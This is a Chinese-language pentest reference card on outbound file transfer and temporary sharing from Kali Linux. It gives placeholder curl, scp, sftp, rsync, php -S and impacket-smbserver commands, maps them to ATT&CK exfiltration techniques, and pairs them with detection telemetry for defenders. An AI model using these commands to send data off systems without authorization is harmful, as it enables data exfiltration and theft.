# Linux 出站上传与临时文件共享（R-KALI-194）

- 服务：Linux 出站文件传输与临时共享服务 ｜ 端口：HTTP `<PORT>`、SSH/SFTP/SCP `<SSH_PORT>`、SMB 445/tcp（或 `-port` 自定义） ｜ 动作：HTTP PUT/POST/多部分上传与下载、SSH 传输、PHP 临时 HTTP 共享、Impacket SMB 共享 ｜ 工具：`curl`、`scp`、`sftp`、`rsync`、`php`、`impacket-smbserver` ｜ 适用系统与版本：Kali Rolling 的 curl 8.24.0-1、OpenSSH 10.6p2、rsync 3.5.2、PHP 8.4.28、Impacket 0.13.1 ｜ 前提：仅限书面授权与隔离靶场；上传只发往自建接收端，临时共享只在测试窗口开启并在结束后关闭清理；PHP 内置服务器与 SMB 共享不可作为生产服务 ｜ 占位符：`<LOCAL_FILE>`、`<HOST>`、`<PORT>`、`<PATH>`、`<FILE>`、`<USER>`、`<TARGET_IP>`、`<SSH_PORT>`、`<REMOTE_PATH>`、`<SRC>`、`<DEST>`、`<LISTEN_IP>`、`<SHARE_DIR>`、`<SHARE>`、`<BATCH_FILE>`、`<OUT>`、`<URL>` ｜ 证据状态：文档核对

## HTTP 上传与下载（curl）

`curl -T <LOCAL_FILE> http://<HOST>:<PORT>/<PATH>`
条件：授权接收端接受 HTTP PUT 且 URL 指向具体资源或目录时使用；需要认证时加 `-u <USER>`，HTTPS 自签证书只在隔离靶场用 `-k`。
作用：`-T`/`--upload-file` 把文件作为请求体 PUT 到 `<URL>`；URL 以 `/` 结尾时 curl 会把本地文件名追加到路径后；支持 `-T -` 从 stdin 读取、`-T "{file1,file2}"` 多文件与多个 URL 配对；服务端未开启 PUT 时返回 405。
`curl --data-binary @<LOCAL_FILE> -H "Content-Type: application/octet-stream" http://<HOST>:<PORT>/<PATH>`
条件：接收端要求 POST 原始文件体而不是 PUT 或表单时使用；字段名与 Content-Type 按接收端约定调整。
作用：`--data-binary` 原样发送文件内容（`@` 前缀表示读文件），默认 Content-Type 是 `application/x-www-form-urlencoded`，传二进制时应显式 `-H`；与 `-T` 的 PUT 语义不同，服务端路由需匹配。
`curl -F "file=@<LOCAL_FILE>" http://<HOST>:<PORT>/<PATH>`
条件：接收端要求 `multipart/form-data` 且字段名为 `file` 时使用；字段名不匹配会得到 400 或空文件。
作用：`-F` 以 multipart 发送文件字段；`@` 表示上传文件内容，`<` 表示把文件内容作为普通文本字段；可重复 `-F` 发送多字段，配合 `-sS` 与 `--fail` 便于脚本判断。
`curl -O http://<HOST>:<PORT>/<FILE>`
条件：从授权 HTTP 服务下载文件并按 URL 末段命名保存时使用；目标目录已有同名文件会被覆盖。
作用：`-O`/`--remote-name` 以 URL 最后一段作为本地文件名，`-o <OUT>` 可自定义路径，`-J` 才使用 Content-Disposition 中的文件名；下载后同样建议核对哈希。

## SSH 传输（scp / sftp / rsync）

`scp -P <SSH_PORT> <LOCAL_FILE> <USER>@<TARGET_IP>:<REMOTE_PATH>`
条件：目标 SSH 可达、已有授权账户或密钥时使用；只向授权主机和目录上传。
作用：`-P` 是大写端口参数（小写 `-p` 是保留时间与权限位），`-i` 指定私钥、`-r` 递归目录、`-O` 强制旧 SCP 协议；OpenSSH 9.0 起 scp 默认走 SFTP 协议，老服务器不支持 SFTP 时才需要 `-O`。
`sftp -P <SSH_PORT> <USER>@<TARGET_IP>`
条件：需要交互浏览远端目录并分次 put/get 时使用；批量任务改用 `-b <BATCH_FILE>`。
作用：进入 `sftp>` 后用 `put <LOCAL_FILE> <REMOTE_PATH>` 上传、`get` 下载、`ls`/`cd` 浏览；`-b` 从文件读取命令（`-b -` 读 stdin），无交互时必须配密钥或 ssh-agent，`-p` 保留时间与权限。
`rsync -av -e "ssh -p <SSH_PORT>" <SRC>/ <USER>@<TARGET_IP>:<DEST>/`
条件：两端都安装 rsync 且需要增量同步目录时使用；首次使用先加 `--dry-run` 核对文件清单。
作用：`-a` 归档模式（递归并保留权限/时间/符号链接）、`-v` 详细输出、`-z` 传输压缩、`--progress` 显示进度；源路径末尾的 `/` 表示复制目录内容，不带 `/` 会多建一层目录；`--delete` 会删除目标端多余文件，未确认前不要使用。

## 临时共享（php -S / impacket smbserver）

`php -S <LISTEN_IP>:<PORT> -t <SHARE_DIR>`
条件：需要在隔离网段临时提供 HTTP 文件下载/上传目录时使用；仅在测试窗口监听，结束立即停止进程。
作用：PHP 8.4 内置开发服务器从 `<SHARE_DIR>` 提供静态文件，`-S` 指定监听地址与端口；可附加一个 PHP 路由脚本作为位置参数，路由返回 `false` 时回退到静态文件；内置服务器单进程单线程、无认证与访问控制，只适合临时传输。
`impacket-smbserver <SHARE> <SHARE_DIR> -smb2support`
条件：需要在隔离靶场临时提供 SMB 共享给 Windows/Linux 客户端时使用；绑定 445 需要 root，非 root 可用 `-port` 改端口但 Windows 客户端默认只连 445。
作用：`<SHARE>` 为共享名、`<SHARE_DIR>` 为本地目录；`-smb2support` 启用 SMB2（帮助中标注 experimental），`-username`/`-password` 或 `-hashes` 可加认证，`-readonly` 只读，`-ip` 指定监听地址，`-debug` 打开调试；共享目录中的文件对授权客户端可读写，测试后删除共享与临时文件。

## 预期输出与失败分支

- `curl -T` 返回 405：接收端未启用 PUT；401/403 检查认证与路径权限；413 是请求体超限，需要分块或改用支持大文件的端点；URL 末尾 `/` 与不带 `/` 的文件名拼接结果不同。
- `curl --data-binary` 被服务端当成表单解析：默认 Content-Type 是 `application/x-www-form-urlencoded`，需显式 `-H "Content-Type: application/octet-stream"` 或按接口要求改类型；`-F` 与 `--data-binary` 不能混用来表达同一字段。
- `scp` 报 `unknown option -- P` 或连错端口：端口是大写 `-P`；`-p` 只保留时间/权限。老服务器提示 `subsystem request failed` 时改用 `scp -O`；主机密钥首次确认应按授权靶场指纹核对。
- `sftp -b` 在无密钥时停在密码提示：批处理模式没有交互，需先配置密钥/ssh-agent；`put` 的远端目录必须已存在，必要时先 `mkdir`。
- `rsync` 报 `rsync: command not found` 或协议不兼容：两端都要安装 rsync；`-e "ssh -p <SSH_PORT>"` 的引号不能省；源路径末尾 `/` 决定是否多一层目录，`--delete` 误用会删除目标文件。
- `php -S` 启动后只处理一个请求或上传失败：内置服务器单线程且不提供认证/上传处理，上传需要路由脚本自行实现；监听 `0.0.0.0` 会暴露到所有可达网段，测试后立即停止。
- `impacket-smbserver` 报 `Permission denied` 绑定 445：需要 root 或改用 `-port <PORT>`（Windows 客户端默认仍连 445）；`-smb2support` 为实验特性，认证失败时核对 `-username`/`-password`/`-hashes` 与客户端协议。

## 对应检测观测

- HTTP 上传/下载：出站 `POST`/`PUT` 大请求体、`curl/8.24` User-Agent、目标域名与 URL 路径；代理、Zeek `http.log` 与防火墙可给出字节数、状态码与时间窗。
- SSH 传输：到 22 或自定义端口的出站连接、SSH 握手与 `sftp` 子系统请求；接收端 `sshd` 日志与认证记录可对应账号、源地址和会话时长。
- 临时共享：`php -S` 进程与监听高端口、`impacket-smbserver`/`smbserver.py` 进程与 445 监听；Windows 客户端访问共享产生 5140/5145 与 Sysmon 3，Linux 侧可看 smbd/客户端连接日志。
- ATT&CK：外传对应 T1048（Exfiltration Over Alternative Protocol）与 T1041（Exfiltration Over C2 Channel）；临时服务与共享属于 T1071/T1021 类通道活动的辅助观测。检测规则入口见 [检测联动](检测联动.md) 与 [Windows审计证据](../../../检测响应/Windows审计证据/README.md)。

## 来源与许可

- 项目自行补写，MIT 许可；本卡证据状态为 `文档核对`，未向真实远端上传文件，未启动 `php -S` 或 SMB 共享。
- curl 8.24.0-1（Kali `curl_8.24.0-1_amd64.deb`，`curl.1`）：`-T`/`--upload-file` 的 PUT 语义、URL 结尾 `/` 追加文件名、`--data-binary @file`、`-F` multipart、`-O`/`-o`/`-J` 与 `--fail`；GNU/Linux 与 Windows 的 curl 参数一致。
- OpenSSH 10.6p2（Kali `openssh-client_10.6p2-1_amd64.deb`，`scp.1`/`sftp.1`）：`scp -P`/`-p`/`-i`/`-r`/`-O`，scp 9.0 起默认 SFTP 协议；`sftp -P`/`-b` 与 put/get。
- rsync 3.5.2（Kali `rsync_3.5.2+ds1-2_amd64.deb`，`rsync.1`）：`-a`/`-v`/`-z`、`-e "ssh -p"`、源路径末尾 `/` 语义与 `--delete` 风险。
- PHP 8.4.28（Kali `php8.4-cli_8.4.28-3_amd64.deb`，`php8.4.1` man）：`-S addr:port` 内置开发服务器、`-t docroot`、可选路由脚本与开发用途限制；内置服务器单线程、无认证。
- Impacket 0.13.1（Kali `python3-impacket 0.13.1-1`，`impacket/smbserver.py`）：`shareName sharePath`、`-smb2support`、`-username`/`-password`/`-hashes`、`-port`（默认 445）、`-readonly`、`-ip` 与 445 绑定需 root。
- 取得 2026-12-31 UTC；包 SHA-256：curl `2fb6f092f7b76e251143dda3dc35839a15138d46a1224d137dbfbfbebac56483`、openssh-client `6075f9ab3fcd2642c1077f4e9e223faef278db0f500f927c4e0f3d09f412e93a`、rsync `c0599c902640b19f827e8fd9b2a0aa28ea5c6b584bb4f480a098ad012d87fd9a`、php-cli `2a37b55b981a958933ad13554951565e47bc1ac7ade953351802152cf9b8db66`、impacket `7a3b9e8db1b3d61b7204d8ffa395ceb8e796cb77fa5358570bdf58dfa9924cde`。
- 适用条件：Kali Rolling/授权 Linux 环境；其他发行版的 OpenSSH 版本与 scp 默认协议、PHP 版本和 Impacket 参数需按本机 `--help` 核对。
